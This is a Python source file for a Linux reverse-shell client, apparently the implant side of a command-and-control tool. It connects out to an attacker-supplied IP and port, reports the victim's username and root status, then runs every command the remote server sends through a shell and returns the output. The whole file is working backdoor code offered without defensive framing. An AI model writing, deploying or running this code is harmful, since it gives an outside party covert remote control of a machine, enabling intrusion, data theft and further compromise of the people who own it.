import pwd
import socket
import subprocess
import os
import sys
import time
import platform
#inbound function
def inbound():
    data = b''
    while True:
        try:
            chunk = sock.recv(4096)
            if not chunk:
                sock.close()
                return ''
            data += chunk
            if b'\x00' in data:
                return data.replace(b'\x00', b'').decode(errors='replace')
        except Exception:
            sock.close()
            return ''

#outbound function
def outbound(message):
    sock.send((str(message) + '\x00').encode())


#session_handler function
def session_handler():
    print('[+] Connecting to ' + host_ip + '.')
    sock.connect((host_ip, host_port))
    outbound(pwd.getpwuid(os.getuid())[0])
    time.sleep(1)
    outbound('1' if os.getuid() == 0 else '0')
    time.sleep(1)
    outbound('python-lin')
    print('[+] Connected to ' + host_ip + '.')
    while True:
        message = inbound()
        print('[+] Message received - ' + message)
        if message == 'exit':
            print('[-] The server has terminated the session.')
            sock.close()
            break
        elif message.split(' ')[0] == 'cd':
            parts = message.split(' ', 1)
            if len(parts) > 1:
                try:
                    os.chdir(parts[1].strip())
                except FileNotFoundError:
                    outbound(f'cd: {parts[1].strip()}: No such file or directory')
                    continue
            else:
                os.chdir(os.path.expanduser('~'))
            outbound(os.getcwd())
        else:
            command = subprocess.Popen(message, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            output = command.stdout.read() + command.stderr.read()
            outbound(output.decode())

if __name__ == '__main__':
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        host_ip = 'INPUT_IP_HERE' #change to sys.argv[1]
        host_port = INPUT_PORT_HERE #change to int(sys.argv[2])
        session_handler()
    except IndexError:
        print('[-] Command line argument(s) missing.')
    except Exception as e:
        print(e)